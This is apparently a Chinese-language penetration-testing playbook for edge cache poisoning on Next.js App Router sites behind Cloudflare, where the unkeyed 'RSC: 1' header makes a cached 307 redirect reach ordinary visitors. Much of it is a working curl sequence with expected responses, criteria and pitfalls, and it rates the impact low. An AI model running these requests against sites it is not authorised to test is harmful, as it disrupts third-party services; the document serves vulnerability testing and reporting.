# Next.js RSC 头未进 CDN 缓存键 → 边缘缓存投毒（200 HTML 变 307）

## 前置条件
- 目标前置 Cloudflare（或同类共享缓存），源站 HTML 响应带 `cache-control: public, s-maxage=<n>`（本例 300）。
- 响应的 `Vary` 只有 `Accept-Encoding`（或至少不含 `RSC`），即 Next.js App Router 的 `RSC: 1` 请求头不在缓存键内。
- 页面 URL 可被边缘缓存（无 Set-Cookie / private / no-store）。
- 无需任何凭据，单次 HTTP 请求即可。

## 步骤
```bash
T='https://<target>'; P='/<any-cacheable-page>'; Q="?zqx=rsc<随机>"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# 0) 基线：全新随机 query 的普通请求应为 200 HTML + cf-cache-status: MISS
curl -sS -k --noproxy '*' -D - -A "$UA" "$T$P$Q" -o base.html
#  期望: HTTP/2 200, content-type: text/html, cache-control: public, s-maxage=300, x-nextjs-cache: HIT

# 1) 投毒：同一 URL 加 RSC: 1
curl -sS -k --noproxy '*' -D - -A "$UA" -H 'RSC: 1' -H 'Accept: */*' "$T$P$Q" -o /dev/null
#  期望: HTTP/2 307, cache-control: public, s-maxage=300, cf-cache-status: MISS,
#        location: <同一 path+query>&_rsc

# 2) 干净请求命中被投毒条目（去掉 RSC 头，恢复浏览器 Accept）
curl -sS -k --noproxy '*' -D - -A "$UA" -H 'Accept: text/html' "$T$P$Q" -o /dev/null
#  期望: HTTP/2 307 + cf-cache-status: HIT + 同样的 location；
#        cf-ray 末段 COLO 可与步骤 1 不同（跨 POP 共享）

# 3) 对照：换一个全新随机 query，应恢复 200（排除整站 307）
curl -sS -k --noproxy '*' -D - -A "$UA" "$T$P?zqx=ctrl<随机>" -o /dev/null
```

## 判据
1. 步骤 1 得到 307 且 `cache-control: public, s-maxage=N`，location 为「同 URL + &_rsc」。
2. 步骤 2 在**不带任何特殊头**的情况下拿到同一个 307，且 `cf-cache-status: HIT`。
3. 步骤 1 与步骤 2 的 `cf-ray` 末段（本例 HKG vs ALA）不同 ⇒ 命中共享缓存而非本机连接复用。
4. 步骤 3 的随机 URL 仍 200 ⇒ 不是整站跳转。

## 影响上限（必须写清，别过度定级）
- location 只由请求 path+query 拼出，始终同源，最终跳回原页面；无法替换 HTML/JS 正文。
- 对普通访客的效果 = 多一跳 307，不构成内容篡改/会话劫持。
- 实测对 Origin / X-Forwarded-Host / Forwarded / Next-Url / Next-Router-State-Tree / X-Original-Host / CF-Connecting-IP 等 20+ 头均无正文差异（响应体字节数一致），不要把它们当投毒向量。
- 定 low。

## 常见失败原因
- 每次都必须用**全新随机 query**：同一 URL 若已有正常缓存条目，会直接 HIT 200，看不到 307。
- 页面若 `Vary` 含 `RSC`、或缓存策略为 private/no-store、或响应带 Set-Cookie，则不成立；换不需要会话的公开页面。
- `curl` 本机有系统代理时必须 `--noproxy '*'`；代理可能自行归一化/剥离请求头。
- 部分 POP 首次 MISS，需等 s-maxage 过期或换 POP 才能观察到跨节点 HIT。

## 清理
投毒条目按 s-maxage 自然过期；测试用随机 query 隔离，避免影响真实 URL。